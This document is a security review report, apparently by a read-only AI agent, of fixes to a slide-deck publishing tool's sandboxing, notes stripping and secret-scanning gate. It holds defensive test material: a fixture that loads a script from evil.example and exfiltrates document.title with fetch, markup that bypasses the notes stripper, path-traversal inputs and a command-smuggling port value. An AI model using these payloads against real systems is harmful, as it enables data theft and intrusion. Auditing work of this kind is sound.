# Fable third review: commit 5a69fe6 (fixes for N1 to N7)

Date: 2026-12-22. Reviewer: Fable security agent, read-only. Repository `keynote_html_claude_skill`, branch `main`,
commit `5a69fe6` (unpushed; `origin/main` is at `8261c4d`, three commits behind).
Scope: the N1 to N7 fixes from `docs/security/fable-rereview-fixes.md` and what they could have broken.

## Verdict

**PASS** (0 Critical, 0 High). New or remaining problems: Critical 0, High 0, **Medium 1**, Low 4, Info 9.

The Medium (R1) is not an exploitable hole, it is a broken control: `node scripts/check-security.mjs --history` now
fails on this very commit, so the GitHub workflow will be red on the first push and on every push after it.
The commit is not pushed yet, so the cheap fix is to amend it before pushing `main` and tagging `v3.1.0`.

## How this was checked

- Read in full: `build-site.mjs`, `serve-editor.py`, `open-editor.sh`, `check-security.mjs`, `scripts/hooks/pre-push`,
  `install-hooks.sh`, `security.yml`, `build-plugin.sh`; the diff of `check.mjs`, `keynote-pro/tools/*.mjs`,
  `install-skill.sh`, `deck-publisher.md`, `deck-workflow/SKILL.md`, `workflows/publish-deck.js`; `publish-deck/SKILL.md`,
  `edit-deck/SKILL.md`, `no-scripts.md`.
- Ran in the repository (nothing written): `check-security.mjs` (ok, 572 text files), `--self-test` (ok), `--history`
  (**fails**, see R1), `build-plugin.sh --check` ("plugin is up to date"), `node --check`, `bash -n`, Python `ast.parse`.
- Ran on fixtures under `<scratch>/rereview3/`:
  - `build-site.mjs --strip-notes`: 66 markup cases; all 45 sample decks (`keynote-pro/examples`, `library`, `template.html`);
    12 option and same-path cases.
  - `serve-editor.py` under Homebrew Python 3.15.3 and Apple Python 3.9.6: 12 allowed and 69 refused paths, 13 Host
    values, 9 methods, HTTP/0.9, HTTP/1.0, a pipelined second request. No server left running.
  - The launcher's symlink loop and port test, copied into a scratch script and run under `/bin/bash` 3.2 (the launcher
    itself was not run).
  - `remoteScan` copied out of `check.mjs` and run on the 46 sample decks and 14 evasion fixtures (no Playwright).
  - The pre-push hook, in a scratch `git clone --shared` of the repository pushing to a scratch bare repository
    (the real repository and its remote were not touched).
- Not run: Playwright, `check.mjs`, `open-editor.sh`. Statements about Playwright behaviour (R4) are from its documented
  behaviour, not verified by running. No network.
- Repository state before and after: only ` M keynote-pro/tools/gen-images.sh`, which was already modified at the start
  and is not part of the commit.

## N1 to N7

| ID | Status | Evidence |
|---|---|---|
| N1 `--strip-notes` gaps | **fixed for all six reported cases; a smaller Low residue remains (R2)** | `build-site.mjs:47-67` (tokenizer: comments, raw-text elements, quote-aware tags), `:68-70` (first `class`, references decoded), `:80` (unclosed note is an error), `:88-94` and `:145` (second check plus removed note texts), `:26-27` (unknown option exits 2), `:155-158` (same destination refused). Run: cases a to f all clean or refused (a1 a2 a3 b d e1 e2 e3 f1 f2 clean; c1 c2 exit 1; `&Tab;` and `&NewLine;` refused by the second check). `--strip-note`, `--stripnotes`, `--out=x`, `--STRIP-NOTES` exit 2. Two decks with one name, two `img/x.png` from different folders, a linked `index.html`, two outside files with one base name, `_ext/` clash, a deck named `index.html` beside the list page: all refused, nothing written. Real deck: `keynote-pro/examples/beyond-slides.html --strip-notes --allow-outside` exits 0, 18 files; engine script byte-identical (81447 chars), 14 of 14 sections, 4 scripts, 7 styles, 0 of 14 `<aside class="notes">` left; the output equals the source with the notes removed and two `../assets/` references rewritten to `_ext/`. Same result (engine identical, sections equal, no notes left, no other difference) for all 45 sample decks; none was refused by the notes check. |
| N2 editor serves through symlinks | **fixed** | `serve-editor.py:30-40` (rules applied to the real path), `:41` (`translate_path` returns exactly the checked file), `:31` (backslash, NUL), `:29` (Host). Run on both Pythons: `link.png -> notes.txt`, `hid.png -> .hiddenfile`, `gitl/a.png`, `g.png -> .git/a.png`, `oth.png -> other.html`, link to a file or folder outside, a link loop, `//.git/a.png`, `///.git/a.png`, `%5c`, `%00`, `..namedfork`, double encoding, case variants, trailing `/`, `.` and space: 0 of 69 served that should not be (the one 200, `e2.png -> kp-editor.html`, is the editor itself, which is allowed). Foreign, missing, upper-case, port-less, trailing-dot and `[::1]` Host: 404. Second pipelined request: not answered. |
| N3 launcher writes through symlinks | **fixed** (read; logic run in isolation) | `open-editor.sh:36` (refuses a link at either name before the first write at `:39`, `:41`), `:21-22` (stop does not follow links), `:31` (1024 to 65535, no leading zero), `:43` (server that did not start is reported, browser not opened). The `[ -L … ] && { …; exit 1; }` loop under `set -e` continues correctly when there is no link (bash 3.2); a dangling link at either name exits 1; ports 80, 1023, 65536, 99999, 0800, `8080;id`, `8e3` refused. |
| N4 `--offline` and WebSocket | **fixed for the main page; popups not covered (R4)** | `check.mjs:116` (`websocket` event adds the host), `:119` (`routeWebSocket` closes remote sockets), `:16-19` (text says WebRTC is not blocked). Every page is made through `guard` (`:122`, `:334`, `:369`, `:398`, `:401`). Not verified by running. |
| N5 static scan | **fixed as far as a regex scan goes; one new blind spot (R5)** | `check.mjs:124-138`: whole file minus the engine, more patterns, engine drift warned (`:126-127`), run-time connection note (`:137`). False positives: **0 of 46** sample decks produce a warning. |
| N6 smaller points | **fixed** | duplicate destination and unknown option: see N1; `translate_path`: N2; port and start check: N3; `build-plugin.sh:47-53` `--check` no longer copies `LICENSE` (it compares at `:50`). |
| N7 gate | **rules fixed; two problems in how it runs (R1, R3)** | `check-security.mjs:28` (any user name, Windows), `:21` (`.jsonl`, `.log`), `:47` (write permissions), `:54` (real SRI hash), `:29` (more hosts, with or without scheme), `:137-138`, `:151-153`, `:157`, `:165` (N1 and N2 fixtures). `pre-push:13-21` worktree per pushed ref. `security.yml`: `contents: read`, checkout pinned by SHA, `persist-credentials: false`. Self-test: all probes caught, no false alarm. |

Also checked:

- `fileURLToPath`: done in `check.mjs:61` and the eight tools in the diff. Still `.pathname` in `keynote-pro/tools/contrast.mjs:6`
  (the theme-file part), `keynote-pro/build-examples.mjs:11`, `scripts/build-skill-refs.mjs:11`, `scripts/build-home.mjs:9` (I4).
- `assemble.mjs` `--lang` / `--dir`: validated before use (`^[a-zA-Z]{2,3}(-[a-zA-Z0-9]{2,8})*$`, `rtl|ltr`); `--theme`,
  `--fonts`, title escaped, function replacements. Sound.
- `build-plugin.sh`: `pinned()` passes the version and hash through the environment and the file as an argument (no shell
  or JS injection); `LICENSE` copy moved after the `--check` exit. Sound.
- `deck-workflow/SKILL.md` step 4: the site is built first and the file list goes into the approval question. Sound (I5).
- Template pin: both template copies hash to `a1258b8c…9386`, equal to `no-scripts.md`. Amending the commit for R1 does not
  change it.
- Plugin in sync: yes, for the working tree and for the committed tree (the hook ran `build-plugin.sh --check` on the
  commit in the scratch clone).
- Secrets and personal data in `5a69fe6`: none. 2151 added lines scanned (keys, tokens, emails, home paths, account ids):
  only the gate's own patterns and probes, `OWNER@users.noreply.github.com`, and the public GitHub handle in the
  repository URL. The eval transcripts this commit deletes were added in `a06eea2`, which is already on `origin/main`, so
  the push publishes nothing new from them. The three unpushed commits add no home path and no secret.

## New findings

### R1 (Medium, broken control, not exploitable). The gate's history scan fails on the commit that adds the gate

Files: `scripts/check-security.mjs:65` and `:173`; `.github/workflows/security.yml:17`; `docs/SECURITY.md` last row.

The file scan skips the gate's own file (`:85-86`), because it holds the planted probes. The history scan (`:173`) does
not. Line 65 holds the literal text `(BEGIN RSA PRIVATE KEY header)`, and now that the file is committed, that line is in
`git log -p`. Confirmed in the repository and in a clone:

```
$ node scripts/check-security.mjs --history
check-security: 1 problem(s)
  [secrets] git history: looks like a secret (-----BEGIN [A-Z ]*PRIVAT)
```

The only match in the whole history is that line (`git log -G` names `5a69fe6`, `scripts/check-security.mjs`). It is a
header with no key, so nothing leaks. The earlier review ran `--history` before the file was committed, which is why it
passed then.

Scenario: the owner pushes `main` and the tag. The pre-push hook passes (it does not run `--history`). The workflow's
first step runs `--history` and fails, on this push and on every later push and pull request. A gate that is always red
is ignored, and a real private key committed later is hidden behind the same message.

Fix (before pushing, by amending, so the literal never enters public history):
1. `check-security.mjs:65`: build the probe from two strings, for example `'-----BEGIN RSA ' + 'PRIVATE KEY-----'`
   (the `ghp_` probe beside it already does this).
2. Run `node scripts/check-security.mjs --history` again; it must print `ok`.
3. Correct the last row of `docs/SECURITY.md` if the wording changes.
If the commit is pushed as it is, the only fix left is to exclude the file from the history scan
(`':!scripts/check-security.mjs'` at `:173`), which also hides that file's history from the scan.

Mechanical rule: the pre-push hook or the self-test runs the history scan once (`--history` takes about a second), so a
gate that fails on its own history cannot be committed unnoticed.

### R2 (Low, residue of N1). Notes still get past `--strip-notes` in markup where the tokenizer and a browser disagree, and the second check shares the tokenizer

File: `plugins/present-in-html/skills/publish-deck/scripts/build-site.mjs:47,53,60` (tokenizer), `:88-93` (check).

`notesLeft` walks `tokens(html)` too, so a region the tokenizer classes as comment or raw text is invisible to both the
stripper and the check; the removed-text check holds only the first 80 characters of text inside the cut. Each case
below exits 0, prints "speaker notes removed from every page" and publishes the note text (confirmed by running):

| Case | Markup | Why |
|---|---|---|
| g | `<!-->` or `<!--->` or `<!-- a --!>`, then a note, then any later comment | a browser ends these comments at once; `:53` searches for the next `-->` |
| i | `</script x>`, `</script/>`, `</style foo="1">`, then a note, then another script or style | a browser ends raw text at `</script` followed by space, `/` or `>`; `:60` needs `</script\s*>` |
| j | inside a note: `<iframe></aside></iframe> more text`, the same with `<noembed>`, `<noframes>`, or a script with `<!-- <script> </script> </aside> -->` | `:47` does not list `iframe`, `noembed`, `noframes`, `plaintext` as raw text, so the cut ends at the inner `</aside>`; the rest of the note is published and **visible on the slide** |
| h | a note inside `<svg><title>…</title></svg>` or `<svg><style>…</style></svg>` | inside SVG these are not raw text in a browser |

Scenario: as in N1, the user says the notes are private, and the deck holds hand-written or imported markup of this
kind. Decks made from the template (`<aside class="notes">…</aside>`) are not affected: all 45 sample decks strip clean.
Low, and narrower than N1 was.

Fix:
1. `:53`: treat `<!-->` and `<!--->` as complete comments and accept `--!>` as an end.
2. `:60`: end raw text at `</name` followed by whitespace, `/` or `>`; add `iframe|noembed|noframes|plaintext` to `RAW`;
   do not treat `title`, `style`, `script` as raw text inside `<svg>` or `<math>`, or simply refuse to strip a page that
   has a notes-like string inside them.
3. Refuse (exit 1) a note that contains a raw-text element, instead of guessing where it ends.
4. Add a check that does not use `tokens()`: on the page text minus the engine script, fail on
   `/class\s*=\s*["'`]?[^"'`>]*(?<![\w-])notes(?![\w-])/i`.

Mechanical rule: add cases g, i, j, h to the gate fixture at `check-security.mjs:133-139`; each must remove the planted
word or make the script exit 1.

### R3 (Low). The pre-push hook checks only the last commit of each pushed ref, not each commit

File: `scripts/hooks/pre-push:3,10-17`.

The comment says "It checks each commit being pushed". It checks out `$lsha`, the tip. Confirmed in the scratch clone:
commit A adds a file with a fake `ghp_` token, commit B deletes it; `git push` of both passes the hook and the remote
history then holds the token (found twice in the remote's `git log -p`). A push with the token in the tip is refused,
also when the working tree has the fix uncommitted (that part works as intended), and `git push main <tag>` checks both
refs. Cleanup is safe: `rm -rf "$WT"` only ever names a `mktemp -d` folder (an empty value makes `git worktree add`
fail and `rm -rf ""` does nothing), `git worktree list` shows no leftover after a pass or a failure, and nothing reads
the ref list from stdin. An interrupted run leaves one stale worktree entry (`git worktree prune` clears it).
By design and acceptable: the gate that runs is the one in the pushed commit, so a commit can weaken its own gate.

Scenario: a key is committed by mistake and removed in the next commit before pushing. The hook passes, and the key is
public. CI's `--history` finds it afterwards, when it is too late (and today CI is red anyway, R1).

Fix: in the hook, also scan the pushed range for secrets:
`git log -p "$rsha".."$lsha"` (all of `$lsha` not on any remote when `$rsha` is all zeros) through the `SECRET` patterns,
for example a `--range A..B` option in `check-security.mjs`. Correct the comment until then.

Mechanical rule: gate fixture in a temporary repository: a token added and removed in two commits must make the hook exit 1.

### R4 (Low, not verified by running). `--offline` and the host list are set per page, so a window the deck opens is not covered

File: `keynote-pro/check.mjs:113-120` (and the plugin copy).

`page.route`, `page.routeWebSocket` and `page.on('request')` apply to that page only. A deck script that calls
`window.open(url)` (Playwright's Chromium does not block popups) gets a new page in the same context with no route and
no listener: the request leaves the machine under `--offline` and the host is not in "the deck contacted". With a URL
built at run time the static scan has nothing to match either. Also, when the installed Playwright has no
`routeWebSocket` (before 1.48), `:119` skips WebSocket blocking without a message.

Fix: set the guard on the context: `const ctx = page.context(); ctx.on('request', …); ctx.on('page', p => p.on('websocket', …));
await ctx.route('**/*', …); await ctx.routeWebSocket(/.*/, …)`. Print a note when `routeWebSocket` is missing.

Mechanical rule: `check.mjs` contains `context().route(` or `ctx.route(`; a fixture deck with
`window.open('http://127.0.0.1:9/')` must show that host in the warnings.

### R5 (Low). The static scan skips everything between `KP3D:START` and `KP3D:END`, and nothing checks that block

File: `keynote-pro/check.mjs:124,129` (and the plugin copy).

The comment says the three.js block is "checked by hash instead". There is no such check in `check.mjs`; the gate hashes
the vendored files in the repository (`check-security.mjs:104-109`), not the block inside a deck. Confirmed: a fixture
with `<!-- KP3D:START fake --><script src="https://evil.example/x.js"></script><script>fetch("https://evil.example/c?"+document.title)</script><!-- KP3D:END -->`
produces no static warning; the same lines outside the markers produce two.

Scenario: a deck from someone else, or slides the builder copied from hostile material, wrap a remote script in the
two markers. Code that runs on load still shows in the run-time host list; code that waits for a click or a timer shows
nowhere, and the reviewer's rule (block unnamed remote code) relies on these warnings.

Fix: skip the block only when it is the real one: extract it, and compare its SHA-256 with the block `add-3d.mjs` writes
(export the block text or its hash from `add-3d.mjs`); otherwise scan it and warn "the 3D block differs from the
reviewed one". Skip at most one block.

Mechanical rule: gate fixture: a remote `<script src>` between fake KP3D markers must produce a warning.

### Info

- **I1. The second notes check refuses harmless decks.** `build-site.mjs:90` flags any tag that has a `class` attribute and
  the word "notes" anywhere in it: `<a class="btn" href="notes.html">`, `<div class="card" title="Release notes">`,
  `<img class="pic" alt="Meeting notes">` all stop `--strip-notes` with "fix the deck by hand" (run). `:92` refuses when
  a note's text (first 80 characters, 12 or more) also appears as slide text. Both fail closed; none of the 45 sample
  decks is hit. Suggest: test only the value of class-like attributes, and say in the message what to change.
- **I2.** `build-site.mjs:21`: `--out --strip-notes` takes `--strip-notes` as the folder name (it still strips). Refuse a
  value that starts with `--`.
- **I3.** The static scan does not see a URL built from parts, `new Image().src`, `location = …`, CSS `@import` or
  `url(https://…)`, `<meta http-equiv="refresh">`, remote `<img>` or `<video>`, `<svg><script href>`, `<base href>`,
  `<a ping>` (11 of 14 evasion fixtures pass unseen). Most fire on load and then appear in the run-time host list. It is
  a visibility aid, as N5 said.
- **I4.** "`fileURLToPath` in every tool" is not complete: `contrast.mjs:6`, `build-examples.mjs:11`,
  `scripts/build-skill-refs.mjs:11`, `scripts/build-home.mjs:9` still use `.pathname`. In a path with a space,
  `build-skill-refs.mjs` breaks `build-plugin.sh`, so the hook and CI fail closed. Robustness only.
- **I5.** Workflow path (`workflows/publish-deck.js:20-21`, `deck-publisher.md:28-29`): the publisher is told to stop on
  "a file the approval did not cover" but receives only the outside and data files, not the approved list. Pass the
  list the user saw as `args.files`.
- **I6.** `docs/SECURITY.md`, last row: "gate passes (`--history`, `--self-test`)" is no longer true for the commit (R1).
- **I7.** Personal data, for the owner to decide, none of it sensitive: `docs/security/fable-rereview-fixes.md` (the
  "How this was checked" part) holds a local scratch path with the user id and a session number; the commit message
  holds a `Claude-Session` link; the author email is the same personal address as in the 30 commits already public.
- **I8.** The working tree has an uncommitted change to `keynote-pro/tools/gen-images.sh` (the CLI path now points at the
  RAM-gated shim). It is not in `5a69fe6`, will not be pushed, and the hook ignores it. Commit it or leave it, knowingly.
- **I9.** Left as before in the gate: CDN hosts are a deny-list (`check-security.mjs:29`); files without an extension
  (for example `scripts/hooks/pre-push`) are not scanned for secrets (`:21`); `${{ github.event.* }}` in a `run:` step is
  not checked (`:43-50`). Narration clips are published with or without `--strip-notes` (they are in the printed list);
  if a clip reads the notes aloud, the user should know.

## Summary for the release

- Blocking by the owner's rule (Critical or High): none. **PASS.**
- Do before pushing, because it is one line and cannot be undone cleanly afterwards: R1.
- Next: R2 (notes), R3 (hook range), R4 and R5 (checker).
